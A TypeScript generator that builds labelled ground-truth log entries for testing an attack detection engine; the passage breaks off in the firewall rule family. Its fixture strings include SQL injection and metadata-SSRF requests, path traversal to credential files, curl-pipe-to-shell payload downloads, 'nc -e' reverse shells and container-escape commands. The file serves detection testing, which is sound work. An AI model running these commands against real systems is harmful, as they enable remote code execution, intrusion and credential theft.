/**
 * 정답셋(ground truth) 결정론적 생성기 — eval/ground-truth.jsonl을 공격·정상 각 200건 이상으로 확장한다.
 *
 * 실행: `npm run gt:generate`
 *
 * 원리:
 *   - LLM/네트워크를 사용하지 않는다. 순수 결정론적 패밀리를(시드 PRNG 없음, 인덱스 산술만)
 *     사용하므로 같은 입력에서 항상 같은 출력이 나온다(멱등).
 *   - 엔진과 동일한 패턴 테이블을 import한다:
 *       SIGMA_RULES(src/data/knowledgeBase.ts) — Sigma 규칙 배열 순서 = 우선순위
 *       HEURISTIC_ATTACK_RULES(server/app.ts)  — 휴리스틱 첫 매칭 우선
 *       maskPII/maskPIIStrict(server/utils/piiMasker.ts) — 매칭 전 마스킹 미러링
 *   - 각 엔트리를 엔진 판정 순서(마스킹 → Sigma → 휴리스틱 → BENIGN/UNKNOWN)와
 *     동일하게 로컬 자기검증한 뒤 출력한다. 의도(expectedAttackId)와 엔진 예측이
 *     다르면 오류를 던지고 아무것도 쓰지 않는다(잘못된 정답셋의 커밋 방지).
 *   - 기존 시드 엔트리(seed)와 병합한다: 중복 id는 첫 등장 우선, 시드는 절대 수정하지
 *     않으며, 이미 존재하는 생성 엔트리는 건너뛴다(재실행 시 파일 내용 불변).
 *
 * 설계 제약(오탐 방지):
 *   - benign 엔트리는 어떤 Sigma/휴리스틱 패턴과도 매칭되면 안 된다. 특히
 *     SIG-FW-007의 'THREAT|vulnerability'는 정규식 대안으로 동작하므로 "threat"/
 *     "vulnerability" 부분 문자열만 있어도 T1021로 매칭된다(엔진 결함, roadmap 백로그).
 *     benign 원문에는 이 두 단어를 절대 사용하지 않는다.
 *   - 모든 엔트리(공격/정상)는 PII/시크릿 필드(email/전화/JWT/password=/api_key=/sid=
 *     등)를 포함하지 않는다 — 마스킹이 공격 페이로드를 소멸시켜 미탐(FN)을 만드는 것을
 *     방지하고 maskPIIStrict를 통과시켜 llmEligible을 보장한다.
 *   - 공격 엔트리의 원문에 시크릿 필드(password= 등)를 넣지 않는다.
 */
import { readFileSync, writeFileSync, renameSync, unlinkSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { SIGMA_RULES } from '../src/data/knowledgeBase.ts';
import { HEURISTIC_ATTACK_RULES } from '../server/app.ts';
import { maskPII, maskPIIStrict, PIIMaskingError } from '../server/utils/piiMasker.ts';

const REPO_ROOT = resolve(import.meta.dirname, '..');
const OUT_PATH = join(REPO_ROOT, 'eval', 'ground-truth.jsonl');

// ---------------------------------------------------------------------------
// 스키마(평가 하네스 scripts/eval_ground_truth.ts의 GroundTruthEntry와 동일 형태)
// ---------------------------------------------------------------------------

type EntryLabel = 'attack' | 'benign';

interface GroundTruthEntry {
  id: string;
  format: string;
  rawLog: string;
  label: EntryLabel;
  expectedAttackId: string;
  acceptableAttackIds: string[];
  sigmaRuleId?: string;
  note?: string;
}

interface DraftEntry extends GroundTruthEntry {
  /** 생성 패밀리의 의도된 판정 근거(자기검증 오류 메시지용) */
  intent: string;
}

const BENIGN_RESOLUTIONS = new Set<string>(['', 'BENIGN', 'UNKNOWN']);

// ---------------------------------------------------------------------------
// 엔진 판정 미러 — server/app.ts의 폴백 경로(sigma → heuristic → BENIGN/UNKNOWN)와 동일
// ---------------------------------------------------------------------------

interface Prediction {
  attackId: string;
  sigmaRuleId: string | null;
  heuristicIndex: number | null;
  maskedLine: string;
  strictMaskOk: boolean;
}

/** 마스킹 → Sigma(배열 순서 첫 매칭) → 휴리스틱(첫 매칭) → BENIGN/UNKNOWN 순으로 판정한다. */
function predictResolution(rawLog: string): Prediction {
  let maskedLine: string;
  let strictMaskOk = true;
  try {
    maskedLine = maskPIIStrict(rawLog);
  } catch (err) {
    if (err instanceof PIIMaskingError) {
      strictMaskOk = false;
      maskedLine = maskPII(rawLog);
    } else {
      throw err;
    }
  }

  for (const rule of SIGMA_RULES) {
    for (const pat of rule.patterns) {
      if (new RegExp(pat, 'i').test(maskedLine)) {
        return { attackId: rule.attackId, sigmaRuleId: rule.id, heuristicIndex: null, maskedLine, strictMaskOk };
      }
    }
  }

  for (let i = 0; i < HEURISTIC_ATTACK_RULES.length; i += 1) {
    if (HEURISTIC_ATTACK_RULES[i].pattern.test(maskedLine)) {
      return {
        attackId: HEURISTIC_ATTACK_RULES[i].attackId,
        sigmaRuleId: null,
        heuristicIndex: i,
        maskedLine,
        strictMaskOk,
      };
    }
  }

  const hasQueryString = maskedLine.includes('?');
  if (
    !hasQueryString &&
    /GET\s+\/(healthz|health|readyz|livez|metrics|static\/|favicon\.ico|robots\.txt)\b/i.test(maskedLine)
  ) {
    return { attackId: 'BENIGN', sigmaRuleId: null, heuristicIndex: null, maskedLine, strictMaskOk };
  }

  return { attackId: 'UNKNOWN', sigmaRuleId: null, heuristicIndex: null, maskedLine, strictMaskOk };
}

// ---------------------------------------------------------------------------
// 엔트리 빌더 헬퍼
// ---------------------------------------------------------------------------

function makeAttack(
  id: string,
  format: string,
  rawLog: string,
  expectedAttackId: string,
  intent: string,
  sigmaRuleId?: string,
  note?: string
): DraftEntry {
  return {
    id,
    format,
    rawLog,
    label: 'attack',
    expectedAttackId,
    acceptableAttackIds: [expectedAttackId],
    sigmaRuleId,
    note,
    intent,
  };
}

function makeBenign(id: string, format: string, rawLog: string, note: string): DraftEntry {
  return {
    id,
    format,
    rawLog,
    label: 'benign',
    expectedAttackId: '',
    acceptableAttackIds: ['', 'BENIGN', 'UNKNOWN'],
    note,
    intent: '어떤 규칙과도 불일치(TN 보장)',
  };
}

/** 시드/기존 파일의 한 줄을 파싱한다(평가 하네스와 동일 검증). */
function parseExistingLine(line: string, lineNo: number): GroundTruthEntry {
  const value = JSON.parse(line) as Record<string, unknown>;
  const id = value.id;
  const format = value.format;
  const rawLog = value.rawLog;
  const label = value.label;
  const expectedAttackId = value.expectedAttackId;
  const acceptableAttackIds = value.acceptableAttackIds;
  if (typeof id !== 'string' || id.length === 0) throw new Error(`기존 정답셋 ${lineNo}번째 줄: id가 올바르지 않습니다`);
  if (typeof format !== 'string' || format.length === 0) throw new Error(`${id}: format이 올바르지 않습니다`);
  if (typeof rawLog !== 'string' || rawLog.trim().length === 0) throw new Error(`${id}: rawLog가 비어 있습니다`);
  if (label !== 'attack' && label !== 'benign') throw new Error(`${id}: label이 올바르지 않습니다`);
  if (typeof expectedAttackId !== 'string') throw new Error(`${id}: expectedAttackId가 문자열이 아닙니다`);
  if (!Array.isArray(acceptableAttackIds) || !acceptableAttackIds.every((x) => typeof x === 'string')) {
    throw new Error(`${id}: acceptableAttackIds가 문자열 배열이 아닙니다`);
  }
  const sigmaRuleId = typeof value.sigmaRuleId === 'string' ? value.sigmaRuleId : undefined;
  const note = typeof value.note === 'string' ? value.note : undefined;
  return { id, format, rawLog, label, expectedAttackId, acceptableAttackIds, sigmaRuleId, note };
}

// ---------------------------------------------------------------------------
// 패밀리아 생성기 — __FAMILIES__ 마커 아래에 append 된다
// ---------------------------------------------------------------------------

// ---------------------------------------------------------------------------
// 공격 패밀리 — Sigma 11종 + 휴리스틱 7종 커버리지
// ---------------------------------------------------------------------------

/** CLF 액세서리 로그 라인 빌더(결정론적 타임스탬프 순환). */
function clfLine(ip: string, day: number, hour: number, request: string, status: number, size: number, ua: string): string {
  return `${ip} - - [2${day}/Dec/2026:${String(hour).padStart(2, '0')}:${String((hour * 7) % 60).padStart(2, '0')}:00 +0000] "${request} HTTP/1.1" ${status} ${size} "-" "${ua}"`;
}

const ATTACK_UAS = ['sqlmap/1.7', 'curl/8.4', 'python-requests/2.31', 'Mozilla/5.0', 'Nikto/2.1.6', 'hydra/9.3', 'Gobuster/3.6'];

/** 공격 CLF 패밀리 빌더 — rows: [ip, day, hour, request, status, size, uaIndex]. */
function clfFamily(
  idPrefix: string,
  intent: string,
  expectedAttackId: string,
  sigmaRuleId: string | undefined,
  note: string,
  rows: Array<[string, number, number, string, number, number, number]>
): DraftEntry[] {
  return rows.map(([ip, day, hour, request, status, size, uaIdx], i) =>
    makeAttack(
      `${idPrefix}-${String(i + 1).padStart(2, '0')}`,
      'clf',
      clfLine(ip, day, hour, request, status, size, ATTACK_UAS[uaIdx % ATTACK_UAS.length]),
      expectedAttackId,
      intent,
      sigmaRuleId,
      note
    )
  );
}

function buildWaf001x(): DraftEntry[] {
  // SIG-WAF-001: union\s+select / or\s+1=1 / sleep\(\d+\) / information_schema
  // 휴리스틱 H1 은 따옴체·공백변형(or 1 = 1, benchmark()까지 커버 — sigma 미매칭 변형도 T1190).
  const sigmaRows: Array<[string, number, number, string, number, number, number]> = [
    ['203.0.113.50', 8, 1, '/search?q=1 UNION SELECT username,mail FROM users--', 200, 512, 0],
    ['203.0.113.51', 8, 1, '/product?id=4 OR 1=1--', 200, 88, 1],
    ['198.51.100.21', 8, 1, '/api/items?sort=(SELECT SLEEP(5))', 200, 12, 2],
    ['203.0.113.52', 8, 2, '/v1/users?filter=information_schema.tables', 200, 640, 3],
    ['203.0.113.53', 8, 2, '/v1/meta?schema=INFORMATION_SCHEMA.COLUMNS', 200, 210, 4],
    ['198.51.100.22', 8, 3, '/search?q=1 union select null,null,null', 200, 64, 1],
    ['192.0.2.31', 8, 3, '/product/77?rev=UNION  SELECT name,price FROM inventory', 403, 0, 5],
    ['203.0.113.54', 8, 4, '/api/v2/query?fields=union select id,created_at from tickets', 200, 320, 2],
    ['203.0.113.55', 8, 4, '/compare?items=union select 1,2', 200, 45, 6],
    ['198.51.100.23', 8, 5, '/api/items?delay=SLEEP(3)', 200, 9, 1],
    ['198.51.100.24', 8, 5, '/api/report?wait=sleep(10)', 500, 0, 2],
    ['203.0.113.56', 8, 6, '/api/orders?status=active OR 1=1--', 200, 128, 0],
    ['203.0.113.57', 8, 6, '/product?id=4 or 1=1 #', 200, 88, 1],
    ['192.0.2.32', 8, 7, '/v1/cart?coupon=union select code from coupons', 200, 76, 3],
    ['192.0.2.33', 8, 7, '/api/ping?probe=select sleep(4)', 200, 5, 2],
  ];
  const heuristicRows: Array<[string, number, number, string, number, number, number]> = [
    // sigma 미매칭 변형 — 휴리스틱 H1 만 매칭(따옴체/공백/함수명).
    ['203.0.113.96', 8, 11, "/search?q=laptop or '1'='1", 200, 890, 0],
    ['198.51.100.40', 8, 11, '/search?q=" or "1"="1', 200, 890, 1],
    ['203.0.113.97', 8, 12, '/api/items?x=1 or 1 = 1', 200, 120, 2],
    ['192.0.2.41', 8, 12, "/api/jobs?fn=benchmark(500000,SHA1('x'))", 200, 34, 3],
  ];
  return [
    ...clfFamily('atk-waf001x', 'SQLi — SIG-WAF-001 매칭', 'T1190', 'SIG-WAF-001', 'SQL 인젝션 — Sigma SIG-WAF-001', sigmaRows),
    ...clfFamily('atk-waf001hx', 'SQLi 변형 — 휴리스틱 H1 단독', 'T1190', undefined, 'SQL 인젝션 변형(따옴체/공백) — 휴리스틱 H1 단독 매칭', heuristicRows),
  ];
}

function buildWaf002x(): DraftEntry[] {
  // SIG-WAF-002: 169\.254\.169\.254 / metadata\.google\.internal / latest/meta-data/iam
  // 주의: sigma 패턴이 'latest/meta-data/iam'(segments 3개)인데 휴리스틱 H4는
  // 'latest/meta-data'(segments 2개)를 T1190으로 매칭한다. /imds?path=latest/meta-data/hostname
  // 같은 hostname 경로는 sigma 미매칭 + H4 매칭 → T1190으로 기대값을 맞춘다.
  const sigmaRows: Array<[string, number, number, string, number, number, number]> = [
    ['203.0.113.60', 8, 3, '/fetch?url=http://169.254.169.254/latest/meta-data/', 200, 128, 1],
    ['203.0.113.61', 8, 3, '/latest/meta-data/iam/security-credentials/', 404, 0, 5],
    ['198.51.100.30', 8, 4, '/proxy?target=metadata.google.internal/computeMetadata/v1/instance/', 200, 96, 2],
    ['192.0.2.44', 8, 4, '/health-check?host=169.254.169.254', 200, 12, 3],
    ['192.0.2.45', 8, 5, '/callback?url=http://169.254.169.254/metadata/v1/', 302, 0, 1],
    ['203.0.113.62', 8, 5, '/open-redirect?next=http://169.254.169.254/latest/user-data', 302, 0, 6],
    ['198.51.100.31', 8, 6, '/ec2/meta?host=169.254.169.254', 200, 32, 1],
    ['198.51.100.32', 8, 7, '/gce/meta?host=metadata.google.internal&project=acme', 200, 48, 3],
    ['203.0.113.64', 8, 7, '/fetch?dest=http://169.254.169.254/computeMetadata/v1/instance/service-accounts/', 200, 156, 2],
    ['192.0.2.46', 8, 8, '/api/probe?uri=metadata.google.internal/computeMetadata/v1/', 400, 0, 5],
    ['192.0.2.47', 8, 8, '/cdn/invalidate?origin=169.254.169.254', 200, 16, 1],
  ];
  // sigma 미매칭 — 휴리스틱 H4(latest/meta-data 세그먼트 2개)만 매칭되는 변형.
  const heuristicRows: Array<[string, number, number, string, number, number, number]> = [
    ['203.0.113.63', 8, 6, '/imds?path=latest/meta-data/hostname', 200, 24, 2],
    ['192.0.2.48', 8, 9, '/meta?path=latest/meta-data/placement/availability-zone', 200, 40, 3],
    ['203.0.113.65', 8, 10, '/debug?fetch=latest/meta-data/network/interfaces/macs/', 400, 0, 6],
  ];
  const entries: DraftEntry[] = [
    ...clfFamily('atk-waf002x', 'IMDS/메타데이터 SSRF — SIG-WAF-002 매칭', 'T1552', 'SIG-WAF-002', '클라우드 메타데이터(IMDS) 접근 시도 — Sigma SIG-WAF-002', sigmaRows),
    ...clfFamily('atk-waf002x', 'IMDS 경로 변형 — 휴리스틱 H4만 매칭(sigma latest/meta-data/iam 불일치)', 'T1190', undefined, 'latest/meta-data/hostname 경로 — 휴리스틱 H4(T1190) 단독', heuristicRows),
  ];
  // id가 겹치지 않도록 두 번째 그룹 접두사를 분리한다.
  return entries.map((entry, idx) => (idx < sigmaRows.length ? entry : { ...entry, id: `atk-waf002x-h-${String(idx - sigmaRows.length + 1).padStart(2, '0')}` }));
}

function buildLin003x(): DraftEntry[] {
  // SIG-LIN-003: curl.*|sh / /bin/(ba)?sh -c / nc -e / wget http
  const entries: DraftEntry[] = [
    makeAttack('atk-lin003x-01', 'syslog', '<165>Dec 29 05:00:00 app01 audit[2211]: curl http://203.0.113.99/payload.sh | sh -c id', 'T1059', '셸 파이프 실행 — SIG-LIN-003', 'SIG-LIN-003', 'curl|sh 파이프 실행 — Sigma SIG-LIN-003'),
    makeAttack('atk-lin003x-02', 'syslog', '<165>Dec 29 05:01:00 app01 audit[2212]: curl -s http://198.51.100.99/stage2 | bash', 'T1059', 'curl|bash — SIG-LIN-003', 'SIG-LIN-003', 'curl|bash 파이프 실행'),
    makeAttack('atk-lin003x-03', 'syslog', '<165>Dec 29 05:02:00 app02 audit[3301]: exe=/bin/sh -c "wget http://203.0.113.99/tool.bin -O /tmp/tool"', 'T1059', '/bin/sh -c + wget — SIG-LIN-003', 'SIG-LIN-003', '셸 -c 실행 및 wget 다운로드'),
    makeAttack('atk-lin003x-04', 'syslog', '<134>Dec 29 05:03:00 web01 kernel: audit: type=1400 arch=c000003e exe=/bin/bash -c "nc -e /bin/sh 203.0.113.99 4444"', 'T1059', 'bash -c + nc -e — SIG-LIN-003', 'SIG-LIN-003', '리버스 쉘 — nc -e'),
    makeAttack('atk-lin003x-05', 'syslog', '<165>Dec 29 05:04:00 app03 audit[4412]: command=nc -e /bin/bash 198.51.100.99 443', 'T1059', 'nc -e — SIG-LIN-003', 'SIG-LIN-003', '리버스 쉘 — nc -e'),
    makeAttack('atk-lin003x-06', 'syslog', '<165>Dec 29 05:05:00 app03 audit[4413]: command=/bin/sh -c "curl http://198.51.100.99/i.sh | sh"', 'T1059', '/bin/sh -c + curl|sh — SIG-LIN-003', 'SIG-LIN-003', '셸 -c 하위 curl|sh'),
    makeAttack('atk-lin003x-07', 'clf', 'app04 cron[4420]: (root) CMD (curl -s http://203.0.113.99/beacon.sh | sh)', 'T1059', 'cron curl|sh — SIG-LIN-003', 'SIG-LIN-003', '크론 잡을 통한 페이로드 실행'),
    makeAttack('atk-lin003x-08', 'kv', 'event=process_start user=www-data parent=nginx command=/bin/sh -c "id"', 'T1059', '/bin/sh -c — SIG-LIN-003', 'SIG-LIN-003', '웹 프로세스 하위 셸 실행'),
    makeAttack('atk-lin003x-09', 'kv', 'event=download user=deploy command=wget http://203.0.113.99/miner.xmrig', 'T1059', 'wget http — SIG-LIN-003', 'SIG-LIN-003', '외부 도구 다운로드'),
    makeAttack('atk-lin003x-10', 'kv', 'event=reverse_shell src=203.0.113.99 dst=10.0.0.5 command=nc -e /bin/sh 203.0.113.99 9001', 'T1059', 'nc -e — SIG-LIN-003', 'SIG-LIN-003', '리버스 쉘 연결'),
    makeAttack('atk-lin003x-11', 'clf', 'app05: exec user=www-data cmd=curl http://198.51.100.99/p.sh | sh', 'T1059', 'curl|sh — SIG-LIN-003', 'SIG-LIN-003', '웹 사용자 하위 파이프 실행'),
    makeAttack('atk-lin003x-12', 'clf', 'app05: exec user=root cmd=/bin/bash -c "curl http://203.0.113.99/x | bash"', 'T1059', 'bash -c + curl|bash — SIG-LIN-003', 'SIG-LIN-003', '루트 권한 셸 실행'),
    makeAttack('atk-lin003x-13', 'syslog', '<165>Dec 29 05:10:00 app06 audit[5510]: curl http://203.0.113.99/a.sh|sh', 'T1059', 'curl|sh 공백없음 — SIG-LIN-003', 'SIG-LIN-003', '파이프 공백 변형'),
    makeAttack('atk-lin003x-14', 'syslog', '<165>Dec 29 05:11:00 app06 audit[5511]: /bin/sh -c "cat /opt/app/config.yml | base64"', 'T1059', '/bin/sh -c — SIG-LIN-003', 'SIG-LIN-003', '설정 파일 수집용 셸 실행'),
    makeAttack('atk-lin003x-15', 'clf', 'container-7d9f: sidecar command=nc -e /bin/bash 203.0.113.99 4444', 'T1059', 'nc -e — SIG-LIN-003', 'SIG-LIN-003', '컨테이너 사이드카 리버스 쉘'),
    makeAttack('atk-lin003x-16', 'kv', 'event=cron_cmd host=app07 command="/bin/bash -c /usr/local/bin/backup.sh"', 'T1059', '/bin/bash -c — SIG-LIN-003', 'SIG-LIN-003', '백업 스크립트 셸 래퍼 실행'),
    makeAttack('atk-lin003x-17', 'syslog', '<165>Dec 29 05:15:00 app07 audit[6612]: exe=/bin/sh -c "wget http://198.51.100.99/tool -O /tmp/tool && chmod +x /tmp/tool"', 'T1059', '/bin/sh -c + wget — SIG-LIN-003', 'SIG-LIN-003', '다운로드 후 실행 준비'),
    makeAttack('atk-lin003x-18', 'clf', 'app08: job runner=deploy cmd=curl -s http://203.0.113.99/stage3 | sh', 'T1059', 'curl|sh — SIG-LIN-003', 'SIG-LIN-003', '배포 잡 페이로드 실행'),
  ];
  return entries;
}

function buildK8s004x(): DraftEntry[] {
  // SIG-K8S-004: pods/exec / privileged":true / nsenter / /host/etc/shadow
  const entries: DraftEntry[] = [
    makeAttack('atk-k8s004x-01', 'clf', 'k8s-audit: api pods/exec namespace=prod pod=web-01 container=app user=svc-deploy', 'T1611', 'pods/exec — SIG-K8S-004', 'SIG-K8S-004', '컨테이너 exec 실행'),
    makeAttack('atk-k8s004x-02', 'syslog', '<134>Dec 29 07:00:00 k8s-master01 kube-apiserver: audit pods/exec resource=pods subresource=exec name=api-5512 user=analyst', 'T1611', 'pods/exec — SIG-K8S-004', 'SIG-K8S-004', 'API 서버 감사 로그 exec'),
    makeAttack('atk-k8s004x-03', 'cef', 'CEF:0|ThreatGraph|K8sAudit|1.0|1002|kubectl exec|9|src=10.0.0.7 dst=10.0.0.9 msg=pods/exec sandbox=web-02 ns=staging', 'T1611', 'pods/exec(CEF) — K8S 룰(순서 4)이 SIEM 룰(순서 11) 우선', 'SIG-K8S-004', 'CEF 포맷 exec — 상위 규칙 우선순위 검증'),
    makeAttack('atk-k8s004x-04', 'clf', 'k8s-audit: pod spec containers[1].securityContext privileged":true hostPath=/host name=sidecar-inject ns=prod', 'T1611', 'privileged":true — SIG-K8S-004', 'SIG-K8S-004', '특권 컨테이너 스펙(사이드카 변형)'),
    makeAttack('atk-k8s004x-05', 'kv', 'event=pod_spec securityContext={"privileged":true} volumeMounts=/host/pod=debug-01', 'T1611', 'privileged":true — SIG-K8S-004', 'SIG-K8S-004', '디버그 파드 특권 볼륨'),
    makeAttack('atk-k8s004x-06', 'syslog', '<134>Dec 29 07:05:00 node-01 kubelet: nsenter --target 4711 --mount --ns -- chroot /host bash', 'T1611', 'nsenter — SIG-K8S-004', 'SIG-K8S-004', '호스트 네임스페이스 진입 시도'),
    makeAttack('atk-k8s004x-07', 'clf', 'k8s-audit: container debug-01 started command=nsenter -t 1 -m -u -i -n -p -- bash', 'T1611', 'nsenter — SIG-K8S-004', 'SIG-K8S-004', '컨테이너 실행 시 nsenter'),
    makeAttack('atk-k8s004x-08', 'syslog', '<134>Dec 29 07:10:00 node-02 kernel: audit type=1400 mount --bind /host/etc/shadow /mnt/shadow', 'T1611', '/host/etc/shadow — SIG-K8S-004', 'SIG-K8S-004', '호스트 그림자 파일 바인드 시도'),
    makeAttack('atk-k8s004x-09', 'clf', 'k8s-audit: pod spec containers[0] securityContext privileged":true name=escape-test ns=default', 'T1611', 'privileged":true — SIG-K8S-004', 'SIG-K8S-004', '특권 파드 생성 시도'),
    makeAttack('atk-k8s004x-10', 'kv', 'event=exec_audit user=svc-ci resource=pods/exec?container=runner pod=ci-8821', 'T1611', 'pods/exec — SIG-K8S-004', 'SIG-K8S-004', 'CI 파드 exec'),
    makeAttack('atk-k8s004x-11', 'syslog', '<134>Dec 29 07:15:00 node-03 kubelet: nsenter --target 1 --mnt -- cat /host/etc/shadow > /dev/shm/x', 'T1611', 'nsenter + /host/etc/shadow — SIG-K8S-004', 'SIG-K8S-004', '호스트 크리덴셜 수집 시도'),
    makeAttack('atk-k8s004x-12', 'clf', 'k8s-audit: api pods/exec namespace=kube-system pod=kube-proxy-xyz container=kube-proxy user=unknown', 'T1611', 'pods/exec — SIG-K8S-004', 'SIG-K8S-004', '시스템 네임스페이스 exec'),
    makeAttack('atk-k8s004x-13', 'kv', 'event=security_context privileged":true pod=web-03 container=app restartCount=2', 'T1611', 'privileged":true — SIG-K8S-004', 'SIG-K8S-004', '재시작 파드 특권 컨텍스트'),
    makeAttack('atk-k8s004x-14', 'cef', 'CEF:0|ThreatGraph|K8sAudit|1.0|1003|escape attempt|10|src=10.0.0.9 dst=10.0.0.11 msg=nsenter chroot /host severity=critical', 'T1611', 'nsenter(CEF) — SIEM 룰(순서 11)보다 K8S 룰(순서 4) 우선', 'SIG-K8S-004', 'CEF 포맷 탈출 시도 — 우선순위 검증'),
  ];
  return entries;
}

function buildCld005x(): DraftEntry[] {
  // SIG-CLD-005: AssumeRole / GetSecretValue / ListBuckets / GetObject.*prod-customer
  const entries: DraftEntry[] = [
    makeAttack('atk-cld005x-01', 'kv', 'event=AssumeRole userId=svc-deploy sourceIpAddress=203.0.113.5 roleName=ci-runner', 'T1530', 'AssumeRole — SIG-CLD-005', 'SIG-CLD-005', '역할 수임 — kv 포맷'),
    makeAttack('atk-cld005x-02', 'clf', 'cloudtrail: eventName=AssumeRole requestParameters.roleArn=arn:aws:iam::123456789012:role/prod-deploy userId=svc-ci', 'T1530', 'AssumeRole — SIG-CLD-005', 'SIG-CLD-005', '프로덕션 역할 수임'),
    makeAttack('atk-cld005x-03', 'clf', 'cloudtrail: eventName=GetSecretValue requestParameters.secretId=prod/db/replica eventSource=secretsmanager.amazonaws.com userId=svc-app', 'T1530', 'GetSecretValue — SIG-CLD-005', 'SIG-CLD-005', '시크릿 조회(레플리카 변형)'),
    makeAttack('atk-cld005x-04', 'kv', 'event=GetSecretValue secretId=staging/api/jwt signingAlgorithm=RS256 callerArn=arn:aws:sts::123456789012:assumed-role/legacy/svc', 'T1530', 'GetSecretValue — SIG-CLD-005', 'SIG-CLD-005', '레거시 역할의 시크릿 조회'),
    makeAttack('atk-cld005x-05', 'clf', 'cloudtrail: eventName=ListBuckets userId=svc-anomaly sourceIpAddress=198.51.100.20', 'T1530', 'ListBuckets — SIG-CLD-005', 'SIG-CLD-005', '버킷 나열 — 비정상 외부 IP'),
    makeAttack('atk-cld005x-06', 'clf', 'cloudtrail: eventName=GetObject requestParameters.bucketName=prod-customer-exports key=2026/Q4.csv', 'T1530', 'GetObject+prod-customer — SIG-CLD-005', 'SIG-CLD-005', '고객 데이터 버킷 객체 조회'),
    makeAttack('atk-cld005x-07', 'kv', 'event=GetObject bucket=prod-customer-backup prefix=db-dump/ userId=svc-report', 'T1530', 'GetObject+prod-customer — SIG-CLD-005', 'SIG-CLD-005', '백업 프리픽스 조회'),
    makeAttack('atk-cld005x-08', 'clf', 'cloudtrail: eventName=AssumeRole userId=ec2-role sourceIpAddress=203.0.113.6 roleName=reader', 'T1530', 'AssumeRole — SIG-CLD-005', 'SIG-CLD-005', 'EC2 역할 수임'),
    makeAttack('atk-cld005x-09', 'kv', 'event=ListBuckets callerIp=192.0.2.70 userAgent=aws-cli/2.15.0', 'T1530', 'ListBuckets — SIG-CLD-005', 'SIG-CLD-005', 'CLI를 통한 버킷 나열'),
    makeAttack('atk-cld005x-10', 'clf', 'cloudtrail: chain=AssumeRole->GetSecretValue userId=svc-lateral sourceIpAddress=198.51.100.25', 'T1530', 'AssumeRole+GetSecretValue 체인 — SIG-CLD-005', 'SIG-CLD-005', '역할 수임 후 시크릿 조회 체인'),
    makeAttack('atk-cld005x-11', 'clf', 'cloudtrail: eventName=GetObject requestParameters.bucketName=prod-customer-logs key=app/2026/12/error.log', 'T1530', 'GetObject+prod-customer — SIG-CLD-005', 'SIG-CLD-005', '고객 로그 버킷 조회'),
    makeAttack('atk-cld005x-12', 'kv', 'event=AssumeRole userId=svc-backup sourceIpAddress=10.0.0.4 roleName=backup-operator', 'T1530', 'AssumeRole — SIG-CLD-005', 'SIG-CLD-005', '백업 역할 수임'),
    makeAttack('atk-cld005x-13', 'clf', 'cloudtrail: eventName=GetSecretValue requestParameters.secretId=prod/payment/gateway eventSource=secretsmanager.amazonaws.com userId=unknown', 'T1530', 'GetSecretValue — SIG-CLD-005', 'SIG-CLD-005', '결제 게이트웨이 시크릿 조회'),
    makeAttack('atk-cld005x-14', 'cef', 'CEF:0|ThreatGraph|CloudTrail|1.0|300001|IAM anomaly|8|src=203.0.113.7 dst=10.0.0.1 msg=AssumeRole from unusual ASN userId=svc-guest', 'T1530', 'AssumeRole(CEF) — CLD 룰(순서 5)이 SIEM 룰(순서 11) 우선', 'SIG-CLD-005', 'CEF 포맷 역할 수임 — 우선순위 검증'),
  ];
  return entries;
}

function buildNgx006x(): DraftEntry[] {
  // SIG-NGX-006: \.\./\.\./ / /etc/passwd / \.env / cmd=whoami / \.git/config
  const rows: Array<[string, number, number, string, number, number, number]> = [
    ['203.0.113.70', 8, 5, '/files?path=../../../../etc/passwd', 200, 0, 1],
    ['203.0.113.71', 8, 5, '/.env', 404, 0, 2],
    ['203.0.113.72', 8, 5, '/debug?cmd=whoami', 200, 8, 0],
    ['198.51.100.50', 8, 6, '/download?f=../../../etc/shadow', 403, 0, 5],
    ['198.51.100.51', 8, 6, '/static/../../config/database.yml', 200, 12, 3],
    ['198.51.100.52', 8, 7, '/images/../../../etc/passwd', 200, 0, 1],
    ['203.0.113.73', 8, 7, '/config/.env.production', 404, 0, 2],
    ['203.0.113.74', 8, 8, '/ping?cmd=whoami&shell=bash', 200, 8, 0],
    ['203.0.113.75', 8, 8, '/.git/config', 404, 0, 5],
    ['192.0.2.55', 8, 9, '/wp/.git/config', 404, 0, 1],
    ['192.0.2.56', 8, 9, '/read?doc=../../package.json', 200, 64, 3],
    ['192.0.2.57', 8, 10, '/files?path=../../etc/hosts', 200, 32, 2],
    ['203.0.113.76', 8, 10, '/app/.env.local', 404, 0, 6],
    ['203.0.113.77', 8, 11, '/proxy?file=../../../../etc/passwd', 200, 0, 1],
    ['198.51.100.53', 8, 11, '/api/debug?cmd=whoami', 200, 8, 0],
    ['198.51.100.54', 8, 12, '/assets/../../../../etc/shadow', 403, 0, 5],
    ['203.0.113.78', 8, 12, '/backup/.env', 404, 0, 2],
    ['203.0.113.79', 8, 13, '/v1/repo?config=../.git/config', 404, 0, 1],
  ];
  return clfFamily('atk-ngx006x', '경로 순회/민감 파일 — SIG-NGX-006 매칭', 'T1083', 'SIG-NGX-006', '경로 순회·민감 파일 열람 시도 — Sigma SIG-NGX-006', rows);
}

function buildFw007x(): DraftEntry[] {
  // SIG-FW-007: 'THREAT|vulnerability'(정규식 대안 — "threat"/"vulnerability" 부분문자열 단독 매칭 결함),
  // IPS-ALERT, dst_port=(22|445|3389|5432), action=allow.*threat
  const entries: DraftEntry[] = [
    makeAttack('atk-fw007x-01', 'syslog', '<38>Dec 29 06:01:00 fw-01 kernel: [IDS] IPS-ALERT sig=4821 severity=critical src=203.0.113.77 dst=10.0.0.2 proto=TCP', 'T1021', 'IPS-ALERT — SIG-FW-007', 'SIG-FW-007', 'IPS 경고 — SIG-FW-007'),
    makeAttack('atk-fw007x-02', 'clf', 'fw-02 ids: IPS-ALERT sig=5522 severity=high src=198.51.100.30 dst=10.0.0.5 proto=TCP', 'T1021', 'IPS-ALERT — SIG-FW-007', 'SIG-FW-007', 'IPS 경고 변형'),
    makeAttack('atk-fw007x-03', 'clf', 'IDS IPS-ALERT sig=6101 category=C2 src=203.0.113.80 dst=10.0.0.9 action=log', 'T1021', 'IPS-ALERT — SIG-FW-007', 'SIG-FW-007', 'C2 카테고리 경고'),
    makeAttack('atk-fw007x-04', 'syslog', '<38>Dec 29 06:05:00 fw-03 kernel: IPS-ALERT sig=7734 severity=medium src=192.0.2.50 dst=10.0.0.11', 'T1021', 'IPS-ALERT — SIG-FW-007', 'SIG-FW-007', '중심 심각도 경고'),
